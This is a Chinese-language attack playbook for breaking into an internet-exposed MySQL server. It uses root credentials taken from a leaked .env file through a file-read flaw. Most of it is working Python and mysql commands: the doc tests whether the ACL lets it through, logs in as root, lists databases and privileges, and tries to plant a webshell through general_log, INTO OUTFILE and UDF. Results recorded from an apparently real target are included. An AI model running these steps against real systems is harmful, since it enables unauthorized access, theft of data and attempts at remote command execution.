# 公网 MySQL 3306 root 凭据（.env 泄漏）单次命中 → 全库读

## 前置条件
- 目标 3306 对公网开放（`naabu -p 3306` / `nmap -p3306 -sV` 确认 open，且握手版本可读）。
- 已通过应用侧缺陷取得**实证口令**（本环境来源：`/home/mm_stat/.env`，经 `Demo::curlPost` 任意文件读取拿到）。属于凭据复用验证，**只试 1~2 次**。
- 依赖：`pip install pymysql`

## Step 0 分层：是 ACL 未放行，还是口令错
```bash
python3 - <<'EOF'
import pymysql
try:
    pymysql.connect(host="TARGET", port=3306, user="nosuchuser_zz", password="x", connect_timeout=8)
except Exception as e:
    print(repr(e))
EOF
```
- `1045 Access denied` → ACL 已放行，可以验口令。
- `1130 Host '...' is not allowed to connect` → IP 白名单，**别再试口令**，改走 SSRF / 内网回连 127.0.0.1:3306。

## Step 1 单次登录 + 读面取证（口令走环境变量，不要落到脚本里）
```bash
MYSQL_PW='<REDACTED>' python3 - <<'EOF'
import os, pymysql
c = pymysql.connect(host="TARGET", port=3306, user="root",
                    password=os.environ["MYSQL_PW"],
                    connect_timeout=8, read_timeout=30, charset="utf8mb4")
cur = c.cursor()
for q in ("SELECT version(),current_user()",
          "SHOW DATABASES",
          "SELECT user,host,super_priv,file_priv FROM mysql.user WHERE user='root'",
          "SELECT @@secure_file_priv, @@plugin_dir, @@datadir",
          "SHOW GRANTS"):
    cur.execute(q)
    print("["+q[:32]+"]", cur.fetchall())
EOF
```
等价客户端：
```bash
mysql -h TARGET -P 3306 -uroot -p --connect-timeout=8 -e "select version(),current_user(),@@secure_file_priv;"
```

**判据**
- `current_user()` = `root@%` → 允许任意来源，不是仅 localhost。
- `mysql.user` 中 `Super_priv=Y` / `File_priv=Y` → 具备改全局变量、LOAD_FILE/INTO OUTFILE、读写文件的基础能力。
- 实测回显参考：`('5.7.44-log','root@%')`；库列表 `information_schema, anyalyze_cloud, mm_stat, mysql, performance_schema, sys`；`mm_stat` 为站点统计库（23 张统计表，如 `daily_statistics`）。

## Step 2 落 webshell / 命令面判否（快速结论，别反复试）
| 尝试 | 实测结果 | 含义 |
|---|---|---|
| `SET GLOBAL general_log_file='/home/mm_stat/i19506.log'` | `ERROR 1231 Variable 'general_log_file' can't be set to the value` | mysqld 用户对站点目录**无写权限**，general_log 落马不通 |
| `SET GLOBAL general_log_file='/tmp/x.log'`、`/var/lib/mysql-files/x.log` | 成功 | 只能写到这两个位置 → 若另有 LFI/文件包含面，可用 `/tmp` 结合 |
| `SELECT ... INTO OUTFILE '/webroot/x.php'` | 受 `secure_file_priv=/var/lib/mysql-files/` 限制 | 只有该目录可写；溢出到 webroot 被拒 |
| UDF（`CREATE FUNCTION ... SONAME 'lib_mysqludf_sys.so'`） | 依赖 `@@plugin_dir` 可写 + 已有 so 文件 | 通常需先有写文件能力，本条链上不成立 |

**结论口径**：数据面（全库读写、导出统计表）已达成；命令执行/webshell 未达成，原因是 `secure_file_priv` 非空 + mysqld 对站点根目录无写权限，**不是口令问题**。后续若拿到同机任意文件写（上传/路径穿越）或 LFI，可回头用 `/tmp` 或 `/var/lib/mysql-files` 衔接。

## 常见失败原因
- `1130 Host is not allowed`：白名单，换内网回连而非口令。
- `1045` 且口令确有实证来源：先确认 `.env` 是否为**旧口令**、账号前后是否有空格/引号、是否要 `auth_plugin='mysql_native_password'`。
- 连接超时但端口 open：可能只有内网监听（`bind-address`），走 SSRF 到 127.0.0.1:3306。
- 落文件全失败：先查 `@@secure_file_priv`，非空就只在指定目录能写。

## 纪律
口令有实证来源 → 只做 1~2 次复用验证；同一集群其他主机可各试 1 次，但**不要**演变成字典/强度验证。